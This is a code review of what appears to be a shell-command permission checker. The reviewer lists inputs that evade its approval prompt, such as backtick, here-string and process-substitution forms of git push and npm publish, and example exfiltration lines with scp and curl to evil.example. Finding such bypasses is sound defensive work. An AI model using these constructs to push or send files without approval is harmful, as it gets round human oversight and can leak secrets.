# 414: review of 411, part 1, reading only (2 January 2027, 18:10 KST)

**Verdict so far: block, for one small mend.** Code `2e18874823e` against `842d2487c6a`. Nothing was run: all of this is by reading.

**1. A push that asked now goes** (`outside.py:315-316`). The "verb cut off" ask now needs bash's reading to fail. Bash can read a line and still nobody judge it.
- ``git <<<`true` push``, ``git <`echo /dev/null` push``, ``npm <<<`true` publish``: the lexer cuts at the backtick. No bracket, so `bracketed` gives nothing; `renamed` drops bash's `git push` because `git` is already named. Base asks, new goes, bash pushes.
- `git <<<a<(x) push`: bash has one here-string word and runs `git push`. `_arrow` (`bash_reading.py:536`) reads two, so `git /dev/fd/63 push` is judged. Same result.
- Mend: remember a cut piece; after the loop, if no command named a send, ask. The named card stays for `git > >(tee log) push`. This changes the approved "only where bash cannot read".
- Also: `_arrow` should say "cannot read" for a bracket stuck behind its target, as words do (`bash_reading.py:343`). Without it `gh pr <<<a<(x) create` goes (on base too).

**2. Brackets inside a word** (your question). `-i<(echo k)`, `--files-from=<(ls)`, `if=<(cat .env)`, `X=<(a) git push`: bash's reader says "cannot read", so the cannot-read card asks, naming no host. Nothing goes; as on base.
`gh pr 2> >(tee log) create`: read whole as `gh pr create 2> /dev/fd/63`; a send card to github.com.

**3. A new ask on ordinary work** (`folder.py:760`). The bracket lines are appended last, so they are judged in the folder after every `cd`. `diff <(sort a) <(sort b) > d.txt; cd ..` should now ask. 409's lines have the same habit.

**Looked at, nothing found:** nesting, quotes, here-documents, `bash -c`, `< <(…)`; `> >(curl -d @- …)` is still judged as its own command; `diff <(…)`, `done < <(…)`, `exec > >(tee log)`, `tee >(…)` (`/dev/…` is no place, `folder.py:786`); fish's second `-c`.

**For part 2:** the lines above; `PLAIN_411`; the time of `bracketed`, and of many `cd` times many bracket lines in `actions.py:1630` (every line is read at every folder: quadratic).

## Part 1b: the mends, `8ee077f1ff0` (2 January, reading only)

**Still block.** Your three lines and `git <<<a<(x) push` ask now. Nothing was run.
- **The excuse goes by program name, not by command** (`outside.py:317-319`): `git status > >(cat); git <<< <(x) push` is excused by the first `git`, and `bracketed` does not see the second (`<<<` is no arrow). Base asks, new goes. Mend: "cannot read" for a bracket as the target of `<<<` or `<<`.
- **A `cd` read apart is applied twice** (`folder.py:779-786`): it is put before `stand[before]`, which is the command it came from. `cd sub; cd ..>/dev/null; cp a b` now asks. `cd sub>/dev/null; cp a out/x`, with `sub/out` a link out, is judged in `sub/sub` and goes (base asks). `..` words still ask (read from the start folder too). Also `cd sub > >(tee log)`. Mend: never put a `cd` before the command it came from.
- **A better folder than it runs in:** in the hold, yes after `(cd sub)`, a pipe, `||` or a failed `cd`: it follows every `cd`, as on base for ordinary lines. The delete reader says "cannot tell" for those. Equal counts by chance need two opposite miscounts; I did not build one.
- `cd ..; cp <(a) x; cd proj` asks: placed before `cd proj` (bash's own walk judges `x` there too).

**`git <$(echo f) push` goes on `main`: yes.** `<$` counts as naming a file, so nothing is cut off. Same for `<<<$(…)` and `>/dev/null$(true)`; `>$(…)` alone asks as an unknown write.
Wider, also on `main`: `scp <$(echo f) a u@evil.example:x` and ``curl <`echo f` -d @k https://evil.example`` go, since only `git`, `gh`, `aws`, `rclone` and publishers ask when cut.
One mend for all of it, own brief: judge every command bash reads whose words differ from the lexer's (`bash_names.renamed` drops it once the program is named).
